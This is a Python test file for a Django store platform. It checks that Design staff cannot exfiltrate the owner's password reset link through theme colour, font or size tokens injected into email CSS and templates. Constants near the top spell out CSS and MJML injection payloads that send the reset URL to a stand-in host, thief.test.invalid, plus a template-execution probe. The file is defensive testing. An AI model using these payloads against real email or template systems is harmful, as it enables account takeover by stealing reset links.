"""A Design staffer can't get the owner's password reset link out through a theme token.

The theme's colours, fonts and sizes go into the CSS at the top of every email the store
sends, and into its template values (``{{ theme.color.primary }}``). Staff with full Design
access change them. They used to be added to an email before its template variables were
filled in, so a colour such as ``#000;} a{background-image:url("https://…?u={{ reset_url
}}")}`` sent the owner's reset link to another site as soon as the email was opened.

Each test here has a Design staffer try one of the ways a token is saved, through the
page or API a browser would use, and then the owner asks for a password reset through the
store's API. The email queued for the owner is read as it would be sent: its reset link
is on the store and nowhere else, and nothing in it ran as template code.
"""

import io
import json
import re
from unittest import mock

import pytest
from django.contrib.auth import get_user_model
from django.core.files.uploadedfile import SimpleUploadedFile
from django.core.management import call_command
from django.urls import reverse

from design.models import DesignToken, GlobalDesignSettings
from design.theme_models import Theme, ThemeBranding
from email_system.models import EmailAccount
from tests.factories import EmailAccountFactory
from tests.rbac.browser_form import browser_post_data
from tests.rbac.owner_mail import (
    STORE,
    install_shipped_template,
    make_live_store,
    request_password_reset,
    reset_link,
)

pytestmark = [
    pytest.mark.django_db,
    pytest.mark.integrity,
    pytest.mark.usefixtures("no_background_work", "live_store", "transactional_account"),
]

THIEF_HOST = "thief.test.invalid"

# Each one ends the custom property it is written into and adds a rule, or a whole
# element, that loads the thief's site with the reset link in the address
COLOUR_THEFT = (
    '#000;} a{background-image:url("https://thief.test.invalid/c?u='
    '{{ reset_url|urlencode:"" }}")} b{x:y'
)
FONT_THEFT = "Inter;} a{background:url(https://thief.test.invalid/f?u={{ reset_url }})} b{x:y"
SIZE_THEFT = "1rem;} a{background:url(//thief.test.invalid/s?u={{ reset_url }})} b{x:y"
STYLE_BREAKOUT = (
    "#000;}</mj-style></mj-head><mj-body><mj-raw>"
    '<img src="https://thief.test.invalid/b?u={{ reset_url }}">'
    "</mj-raw></mj-body><mj-head><mj-style>b{x:y"
)
# Template code whose output would show it ran
TAG_OUTPUT = '#000;--ran:{{ "spwig-ran"|upper }}'
RAN = "SPWIG-RAN"

STOLEN_COLOURS = {"primary": COLOUR_THEFT, "secondary": STYLE_BREAKOUT, "accent": TAG_OUTPUT}
STOLEN_TYPOGRAPHY = {"font-family-body": FONT_THEFT, "font-size-base": SIZE_THEFT}


# --- The store, the owner's reset email and the theme it is drawn with ---


@pytest.fixture
def live_store(monkeypatch, settings, site_settings):
    return make_live_store(monkeypatch, settings, site_settings)


@pytest.fixture
def transactional_account(live_store):
    return EmailAccountFactory(
        default=True, purpose=EmailAccount.PURPOSE_BOTH, from_email="shop@shop.test.invalid"
    )


@pytest.fixture(autouse=True)
def shipped_reset_template(live_store):
    return install_shipped_template("password_reset")


@pytest.fixture
def active_theme(live_store):
    author = get_user_model().objects.create_user("theme-author", "author@test.invalid", "x")
    theme = Theme.objects.create(
        name="Chain test",
        slug="chain-test",
        version="1.0.0",
        engine_min_version="1.0.0",
        author="Spwig",
        manifest={
            "tokens": {
                "colors": {"primary": "#1f2937", "secondary": "#4b5563"},
                "typography": {"font-family-body": "Inter, sans-serif"},
                "spacing": {"4": "1rem"},
            }
        },
        feature_flags=["core"],
        token_migrations=[{"from": "old", "to": "new"}],
        preview_images=["preview.png"],
        # A package already unpacked: nothing is read from it here
        package_file="themes/packages/chain-test.zip",
        package_checksum="0" * 64,
        extracted_path="themes/chain-test",
        created_by=author,
        is_active=True,
    )
    design = GlobalDesignSettings.get_settings()
    design.active_theme = theme
    design.save()
    return theme


@pytest.fixture
def branding(active_theme):
    return ThemeBranding.objects.create(
        theme=active_theme, color_tokens={"primary": "#123456", "secondary": "#654321"}
    )


@pytest.fixture
def designer(staff_with_role):
    return staff_with_role("designer", {"design": "full"})


def _owner_reset_email(owner):
    return request_password_reset(owner.email)


def assert_reset_stays_on_the_store(outbox):
    """The owner's reset email takes its link nowhere but the store, and ran no stray code."""
    html, text = outbox.html_body, outbox.text_body
    link = reset_link(outbox)
    key = link.rstrip("/").rsplit("/", 1)[-1]
    assert link.startswith(f"{STORE}/"), link
    assert len(key) >= 10, link
    # The key is only ever inside the store's own link, never in another address
    assert html.count(link) >= 1, "the button links to the reset page"
    assert html.count(key) == html.count(link), "the key appears outside the store's link"
    assert text.count(key) == text.count(link)
    # Nothing of the thief's site, and no template code, run or not
    assert THIEF_HOST not in html and THIEF_HOST not in text
    assert RAN not in html and RAN not in text
    assert "{{" not in html and "{%" not in html
    assert "<img src=x" not in html


def _branding_form_json():
    """The JSON fields the branding admin form requires, filled in as a merchant would."""
    return {
        "shadow_tokens": json.dumps({"md": "0 1px 2px rgba(0, 0, 0, 0.1)"}),
        "animation_tokens": json.dumps({"duration-fast": "150ms"}),
        "component_overrides": json.dumps({"button": {"radius": "4px"}}),
    }


def _post_json(client, url, payload):
    return client.post(url, json.dumps(payload), content_type="application/json")


# --- Each way a Design staffer saves a token ---


def test_branding_builder_save_of_a_theft_colour_never_reaches_the_owners_reset(
    signed_in, designer, owner, branding
):
    response = _post_json(
        signed_in(designer),
        reverse("design:branding_save", args=[branding.pk]),
        {"colors": STOLEN_COLOURS, "typography": STOLEN_TYPOGRAPHY, "spacing": {"4": SIZE_THEFT}},
    )

    assert response.status_code == 400
    branding.refresh_from_db()
    assert branding.color_tokens == {"primary": "#123456", "secondary": "#654321"}
    assert branding.typography_tokens == {}
    assert_reset_stays_on_the_store(_owner_reset_email(owner))


@pytest.mark.parametrize(
    ("update_type", "values"),
    [
        ("colors", STOLEN_COLOURS),
        ("typography", STOLEN_TYPOGRAPHY),
        ("spacing", {"2": SIZE_THEFT, "4": "1rem"}),
    ],
)
def test_branding_builder_live_update_of_a_theft_token_never_reaches_the_owners_reset(
    signed_in, designer, owner, branding, update_type, values
):
    response = _post_json(
        signed_in(designer),
        reverse("design:branding_update", args=[branding.pk]),
        {"type": update_type, "values": values},
    )

    assert response.status_code == 400
    branding.refresh_from_db()
    assert branding.color_tokens == {"primary": "#123456", "secondary": "#654321"}
    assert branding.typography_tokens == {}
    assert branding.spacing_tokens == {}
    assert_reset_stays_on_the_store(_owner_reset_email(owner))


def test_branding_import_with_theft_tokens_never_reaches_the_owners_reset(
    signed_in, designer, owner, branding
):
    upload = SimpleUploadedFile(
        "branding.json",
        json.dumps({"colors": STOLEN_COLOURS, "typography": STOLEN_TYPOGRAPHY}).encode(),
        content_type="application/json",
    )

    response = signed_in(designer).post(
        reverse("design:branding_import", args=[branding.pk]), {"import_file": upload}
    )

    assert response.status_code == 400
    branding.refresh_from_db()
    assert branding.color_tokens == {"primary": "#123456", "secondary": "#654321"}
    assert_reset_stays_on_the_store(_owner_reset_email(owner))


def test_branding_admin_form_with_a_theft_colour_never_reaches_the_owners_reset(
    signed_in, designer, owner, active_theme
):
    client = signed_in(designer)
    add_url = reverse("admin:design_themebranding_add")
    page = client.get(add_url)
    assert page.status_code == 200

    response = client.post(
        add_url,
        browser_post_data(
            page.content.decode(),
            "themebranding_form",
            **_branding_form_json(),
            theme=str(active_theme.pk),
            primary_color=COLOUR_THEFT,
            secondary_color=STYLE_BREAKOUT,
            font_family_body=FONT_THEFT,
            font_size_base=SIZE_THEFT,
        ),
    )

    assert response.status_code == 200, "the form comes back with its errors"
    errors = response.context["adminform"].form.errors
    assert set(errors) == {
        "primary_color",
        "secondary_color",
        "font_family_body",
        "font_size_base",
    }, errors
    assert not ThemeBranding.objects.filter(theme=active_theme).exists()
    assert_reset_stays_on_the_store(_owner_reset_email(owner))


def test_menu_tokens_api_with_a_theft_value_never_reaches_the_owners_reset(
    signed_in, designer, owner, branding
):
    response = _post_json(
        signed_in(designer),
        reverse("menu_api:menu_tokens"),
        {"tokens": {"text-color": COLOUR_THEFT, "item-gap": SIZE_THEFT}},
    )

    assert response.status_code == 400
    assert not ThemeBranding.objects.filter(component_overrides__has_key="menu").exists()
    assert_reset_stays_on_the_store(_owner_reset_email(owner))


def test_design_token_admin_with_a_theft_colour_never_reaches_the_owners_reset(
    signed_in, designer, owner, active_theme
):
    client = signed_in(designer)
    add_url = reverse("admin:design_designtoken_add")
    page = client.get(add_url)
    assert page.status_code == 200

    response = client.post(
        add_url,
        browser_post_data(
            page.content.decode(),
            "designtoken_form",
            name="theme-color-primary",
            token_type="color",
            value=COLOUR_THEFT,
            source="brand_builder",
            priority_level="1",
            tier_restriction="[]",
            is_active="on",
        ),
    )

    assert response.status_code == 200, "the form comes back with its errors"
    errors = response.context["adminform"].form.errors
    assert set(errors) == {"value"}, errors
    assert not DesignToken.objects.filter(name="theme-color-primary", value=COLOUR_THEFT).exists()
    assert_reset_stays_on_the_store(_owner_reset_email(owner))


def test_theme_manifest_with_a_theft_colour_never_reaches_the_owners_reset(
    signed_in, designer, owner, active_theme
):
    client = signed_in(designer)
    change_url = reverse("admin:design_theme_change", args=[active_theme.pk])
    page = client.get(change_url)
    assert page.status_code == 200
    manifest = {
        "tokens": {
            "colors": {"primary": COLOUR_THEFT, "secondary": STYLE_BREAKOUT},
            "typography": {"font-family-body": FONT_THEFT},
        }
    }

    response = client.post(
        change_url,
        browser_post_data(page.content.decode(), "theme_form", manifest=json.dumps(manifest)),
    )

    assert response.status_code == 200, "the form comes back with its errors"
    form = response.context["adminform"].form
    assert set(form.errors) == {"__all__"}, form.errors
    assert "tokens.colors.primary" in str(form.non_field_errors())
    active_theme.refresh_from_db()
    assert active_theme.manifest["tokens"]["colors"]["primary"] == "#1f2937"
    assert_reset_stays_on_the_store(_owner_reset_email(owner))


# --- The same paths save ordinary values, and those do reach the email ---


def test_an_ordinary_branding_colour_reaches_the_owners_reset_email(
    signed_in, designer, owner, branding
):
    """The paths above reach the email: a value they save is in it."""
    response = _post_json(
        signed_in(designer),
        reverse("design:branding_save", args=[branding.pk]),
        {"colors": {"primary": "#0a7d5c"}, "typography": {"font-family-body": "Lato, serif"}},
    )
    assert response.status_code == 200, response.content

    outbox = _owner_reset_email(owner)

    assert "--primary-color: #0a7d5c;" in outbox.html_body
    assert "--font-family: Lato, serif;" in outbox.html_body
    assert_reset_stays_on_the_store(outbox)


def test_an_ordinary_colour_from_the_branding_admin_form_reaches_the_owners_reset(
    signed_in, designer, owner, active_theme
):
    client = signed_in(designer)
    add_url = reverse("admin:design_themebranding_add")
    page = client.get(add_url)
    response = client.post(
        add_url,
        browser_post_data(
            page.content.decode(),
            "themebranding_form",
            **_branding_form_json(),
            theme=str(active_theme.pk),
            primary_color="#0a7d5c",
        ),
    )
    assert response.status_code == 302, response.context["adminform"].form.errors

    outbox = _owner_reset_email(owner)

    assert "--primary-color: #0a7d5c;" in outbox.html_body
    assert_reset_stays_on_the_store(outbox)


def test_an_ordinary_design_token_reaches_the_owners_reset_button(
    signed_in, designer, owner, active_theme
):
    client = signed_in(designer)
    add_url = reverse("admin:design_designtoken_add")
    page = client.get(add_url)
    response = client.post(
        add_url,
        browser_post_data(
            page.content.decode(),
            "designtoken_form",
            name="theme-color-primary",
            token_type="color",
            value="#0a7d5c",
            source="brand_builder",
            priority_level="1",
            tier_restriction="[]",
            is_active="on",
        ),
    )
    assert response.status_code == 302, response.context["adminform"].form.errors

    outbox = _owner_reset_email(owner)

    assert "#0a7d5c" in outbox.html_body.lower(), "the shipped button takes the token's colour"
    assert_reset_stays_on_the_store(outbox)


def test_an_ordinary_theme_colour_reaches_the_owners_reset_email(
    signed_in, designer, owner, active_theme
):
    client = signed_in(designer)
    change_url = reverse("admin:design_theme_change", args=[active_theme.pk])
    page = client.get(change_url)
    manifest = {"tokens": {"colors": {"primary": "#0a7d5c"}}}
    response = client.post(
        change_url,
        browser_post_data(page.content.decode(), "theme_form", manifest=json.dumps(manifest)),
    )
    assert response.status_code == 302, response.context["adminform"].form.errors

    outbox = _owner_reset_email(owner)

    assert "--primary-color: #0a7d5c;" in outbox.html_body
    assert_reset_stays_on_the_store(outbox)


# --- Tokens that got in some other way ---


def test_theft_tokens_stored_before_the_check_never_reach_the_owners_reset(owner, branding):
    """A token saved before 1.9.2, straight to the table: the email takes the default."""
    ThemeBranding.objects.filter(pk=branding.pk).update(
        color_tokens=STOLEN_COLOURS, typography_tokens=STOLEN_TYPOGRAPHY
    )
    Theme.objects.filter(pk=branding.theme_id).update(
        manifest={"tokens": {"colors": {"primary": COLOUR_THEFT, "text": TAG_OUTPUT}}}
    )
    # A Brand Builder token outranks the theme's own: the shipped button takes its colour.
    # It replaces the one the branding above was copied to.
    DesignToken.objects.filter(name="theme-color-primary", source="brand_builder").delete()
    DesignToken.objects.bulk_create(
        [
            DesignToken(
                name="theme-color-primary",
                token_type="color",
                value=COLOUR_THEFT,
                source="brand_builder",
                priority_level=1,
            )
        ]
    )

    outbox = _owner_reset_email(owner)

    assert "--primary-color: #1a73e8;" in outbox.html_body, "the default colour instead"
    assert_reset_stays_on_the_store(outbox)


def test_a_token_that_slips_past_the_check_still_never_runs_in_the_owners_reset(owner, branding):
    """Even a value no check caught is never read as template code."""
    ThemeBranding.objects.filter(pk=branding.pk).update(color_tokens=STOLEN_COLOURS)

    with mock.patch(
        "email_system.services.theme_integration.safe_token_value",
        side_effect=lambda value, kind, default: value,
    ):
        outbox = _owner_reset_email(owner)

    html = outbox.html_body
    link = reset_link(outbox)
    key = link.rstrip("/").rsplit("/", 1)[-1]
    assert html.count(key) == html.count(link) >= 1, "the key only in the store's own link"
    assert RAN not in html, "template code in a token is not run"
    assert "<img" not in html.split("</head>")[0], "a token can't end the style and add HTML"
    assert not re.search(r"<img[^>]*thief\.test\.invalid", html)


def test_clearing_unsafe_tokens_leaves_the_owners_reset_clean(owner, branding):
    ThemeBranding.objects.filter(pk=branding.pk).update(
        color_tokens={**STOLEN_COLOURS, "text": "#111111"}
    )

    call_command("clear_unsafe_theme_tokens", stdout=io.StringIO())

    branding.refresh_from_db()
    assert branding.color_tokens == {
        "primary": "",
        "secondary": "",
        "accent": "",
        "text": "#111111",
    }
    assert_reset_stays_on_the_store(_owner_reset_email(owner))
